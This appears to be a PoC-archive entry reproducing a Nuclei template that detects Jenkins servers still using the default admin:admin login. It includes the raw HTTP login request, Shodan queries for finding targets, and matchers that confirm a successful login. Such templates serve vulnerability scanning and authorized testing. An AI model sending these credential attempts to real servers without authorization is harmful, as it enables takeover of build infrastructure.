---
title: 'jenkins-weak-password: Jenkins Default Login'
cve: ''
severity: 高危
type: ''
vendor: jenkins
product: Jenkins
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/jenkins/jenkins-default.yaml
biupoc_url: https://poc.biu.life/ti/V4MtKDgADgnbweXN9srwe4c2jfXMYvFKxkvlHCPMY2t9OHS41LpT38y-QS4fV-s-lq852g8OZW2hxNH6qJp6Mw
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/jenkins/jenkins-default.yaml
- https://www.invicti.com/web-application-vulnerabilities/jenkins-weak-password
- https://www.acunetix.com/vulnerabilities/web/jenkins-weak-password/
- https://www.geeksforgeeks.org/devops/what-is-the-default-jenkins-password/
- https://stackoverflow.com/questions/25041125/default-jenkins-user-password
- https://securityelites.com/default-passwords/jenkins-ci-cd-server/
- https://hackviser.com/tactics/pentesting/services/jenkins
- https://www.cobalt.io/vulnerability-wiki/inf1/network-weak-default-jenkins-credentials
---

# jenkins-weak-password: Jenkins Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/V4MtKDgADgnbweXN9srwe4c2jfXMYvFKxkvlHCPMY2t9OHS41LpT38y-QS4fV-s-lq852g8OZW2hxNH6qJp6Mw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Jenkins
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Jenkins credentials of admin:admin were discovered.

## PoC

```yaml
id: jenkins-weak-password

info:
  name: Jenkins Default Login
  author: Zandros0
  severity: high
  description: Jenkins credentials of admin:admin were discovered.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:jenkins:jenkins:*:*:*:*:*:*:*:*
  metadata:
    product: jenkins
    vendor: jenkins
    shodan-query:
      - cpe:"cpe:2.3:a:jenkins:jenkins"
      - http.favicon.hash:"81586312"
      - product:"jenkins"
      - x-jenkins
      - title:"Jenkins"
    max-request: 3
  tags: jenkins,default-login,vuln

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /j_spring_security_check HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        j_username=admin&j_password=admin&from=%2F&Submit=Sign+in
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains(body_3, "/logout")'
          - 'contains(body_3, "<title>Dashboard -") || contains(body_3, "Dashboard [Jenkins]")'
        condition: and
# digest: 490a0046304402205a24d467257670c8b6fe225fae24f77e6fc3ed9665a8f362e626301104dd777f022029f4b907bdf527b318a55f748ac58fe7b91a815d5d99cd27708bccf73ee5b5b5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jenkins-weak-password-jenkins-default-login.yaml`](../../pocs/2025/2025_jenkins-weak-password-jenkins-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/jenkins/jenkins-default.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/jenkins/jenkins-default.yaml
- https://www.invicti.com/web-application-vulnerabilities/jenkins-weak-password
- https://www.acunetix.com/vulnerabilities/web/jenkins-weak-password/
- https://www.geeksforgeeks.org/devops/what-is-the-default-jenkins-password/
- https://stackoverflow.com/questions/25041125/default-jenkins-user-password
- https://securityelites.com/default-passwords/jenkins-ci-cd-server/
- https://hackviser.com/tactics/pentesting/services/jenkins
- https://www.cobalt.io/vulnerability-wiki/inf1/network-weak-default-jenkins-credentials
